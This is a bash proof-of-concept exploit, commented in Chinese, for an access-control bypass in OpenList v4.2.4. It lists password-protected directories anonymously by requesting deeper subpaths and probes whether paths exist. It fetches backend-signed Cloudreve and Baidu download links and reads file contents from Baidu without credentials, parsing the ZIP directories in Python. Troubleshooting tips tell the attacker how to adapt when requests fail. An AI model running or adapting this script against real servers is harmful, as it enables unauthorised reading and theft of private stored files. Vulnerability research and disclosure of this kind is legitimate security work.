#!/usr/bin/env bash
# OpenList v4.2.4 meta 口令「精确路径等值校验」绕过验证
# 匿名列目录 -> 逐层下钻 -> /api/fs/get 取后端带签名下载直链
# 已实测存储驱动：Cloudreve V4（sign 直链）、Baidu（nd7.baidupcs.com 预签名 dlink，零鉴权可读正文）
# 用法: bash poc.sh http://<OPENLIST_HOST>:5244
# 本机有系统代理时务必 --noproxy '*'，否则会命中代理侧假响应
set -u
H="${1:?usage: $0 http://host:5244}"

list() { curl --noproxy '*' -sk -X POST "$H/api/fs/list" -H 'Content-Type: application/json' \
  --data "{\"path\":\"$1\",\"password\":\"\",\"page\":1,\"per_page\":200,\"refresh\":false}"; echo; }

meta() { curl --noproxy '*' -sk -X POST "$H/api/fs/get" -H 'Content-Type: application/json' \
  --data "{\"path\":\"$1\",\"password\":\"\"}"; echo; }

echo '== 1) 挂载清单（guest 可见性基线） =='
list "/"

echo '== 2) 阴性对照：受保护挂载根应返回 code=403 =='
for m in Cloudreve Dropbox Baidu; do printf '%-12s ' "/$m"; list "/$m"; done

echo '== 3) 深度>=2 子路径绕过（期望 code=200 + 真实目录项） =='
for p in /Cloudreve/Sub /Cloudreve/Sub/Deep /Baidu/<sub>; do printf '%-24s ' "$p"; list "$p"; done

echo '== 4) 存在性 oracle：code=200 存在 / code=500 object not found 不存在 =='
list "/Cloudreve/Sub/zz_no_such_dir"

echo '== 5) 文件元信息 + 后端带签名直链（Cloudreve V4） =='
meta "/Cloudreve/Sub/Deep/<FILE>"

echo '== 6) Baidu 驱动：raw_url 是 nd7.baidupcs.com 预签名 dlink，零鉴权可直接取正文 =='
# 先从 step 5 的同一份 /api/fs/get 响应里取 data.raw_url（provider=Baidu），再：
#   RAW='https://nd7.baidupcs.com/file/<sign>...&fid=<uk>-250528-<fsid>&size=<n>&vuk=<uk>...'
# ① 头部 1KB：判据 HTTP 206 + Content-Type: application/zip + Content-Range: bytes 0-1023/<n> + 首 4 字节 504b0304
curl --noproxy '*' -sS -D - -H 'Range: bytes=0-1023' -o /tmp/ol_head.bin "$RAW"
xxd -l 8 /tmp/ol_head.bin
# ② 尾部 128KB：只下尾段即可读 zip 中央目录（不需全包）
SIZE=<n>
START=$((SIZE-131072))
curl --noproxy '*' -sS -H "Range: bytes=${START}-$((SIZE-1))" -o /tmp/ol_tail.bin "$RAW"
python3 - <<'PY'
import struct
d=open('/tmp/ol_tail.bin','rb').read()
i=0; names=[]
while True:
    i=d.find(b'PK\x01\x02', i)
    if i<0: break
    try: n=struct.unpack_from('<H', d, i+28)[0]
    except Exception: break
    if 0<n<512: names.append(d[i+46:i+46+n].decode('utf-8','replace'))
    i+=4
print(len(names),'entries'); print('\n'.join(names[:20]))
PY

cat <<'EOF'
判读要点
  code=200 data.content=[{name,is_dir,size,modified}]  -> 绕过成立，拿到真实目录项
  code=403 "password is incorrect or you have no permission" -> 该【精确路径】设了口令；改打其更深子路径或兄弟路径
  code=500 "failed get objs: failed get dir: object not found" -> 路径不存在，同一端点即目录存在性 oracle
  /api/fs/get code=200 data.provider=<驱动名> + data.raw_url=<带 sign 的直链> -> 绕过文件正文读取，且直链由后端存储直接签发
    · provider=Cloudreve V4 -> https://<BACKEND_HOST>/api/v4/file/content/<id>/0/<name>?download=true&sign=<base64>%3D:<unix_ts>
    · provider=Baidu      -> https://nd7.baidupcs.com/file/<sign>...&fid=<uk>-250528-<fsid>&size=<n>&vuk=<uk>...
    · sign 里尾部的 unix_ts 是过期时刻，观察样本约 30 分钟有效期
    · 两类 URL 都不经过 OpenList，第三方在有效期内零凭据可直接下载
  Baidu dlink 判据（本次实测）：不带任何 Cookie/Authorization GET raw_url
    - 200/206 + Content-Type: application/zip|octet-stream 且首 4 字节 PK\x03\x04 -> 真实字节，链路成立
    - 403/AccessDenied 且响应是百度错误页 -> dlink 过期（重签一次）或该文件被百度侧策略拦（大文件见过 403）
    - 该结论只覆盖 OpenList 用存储 Cookie 代签的 dlink；百度官方 API（/api/download、/rest/2.0/xpan/file?method=filemetas）
      确实需要 bdstoken/Cookie/签名，不要混为一谈
归一化与穿越的反例
  /m/、/m/.、/m// 被归一化回挂载根 -> 仍 403，不是绕过点
  /a/../m、/m/.. 被 "using relative path is not allowed" 拒绝 -> 不要靠 ../ 打，靠拼更深一级目录名
失败排查
  · 全部 401 / 未登录 -> guest 不可见挂载（allow_mounted=false），需先拿 token
  · 挂载根直接 200 -> 目标没设 meta 口令，更弱配置，直接枚举即可
  · 所有深度都 403 -> 版本已修复（口令前缀继承）或每层单独设了口令
  · fs/get 返回 raw_url 为空或报错 -> 该驱动需登录，或后端拒绝签发
  · 全部请求被 502/伪造页拦 -> 去掉代理重试（--noproxy '*'）
EOF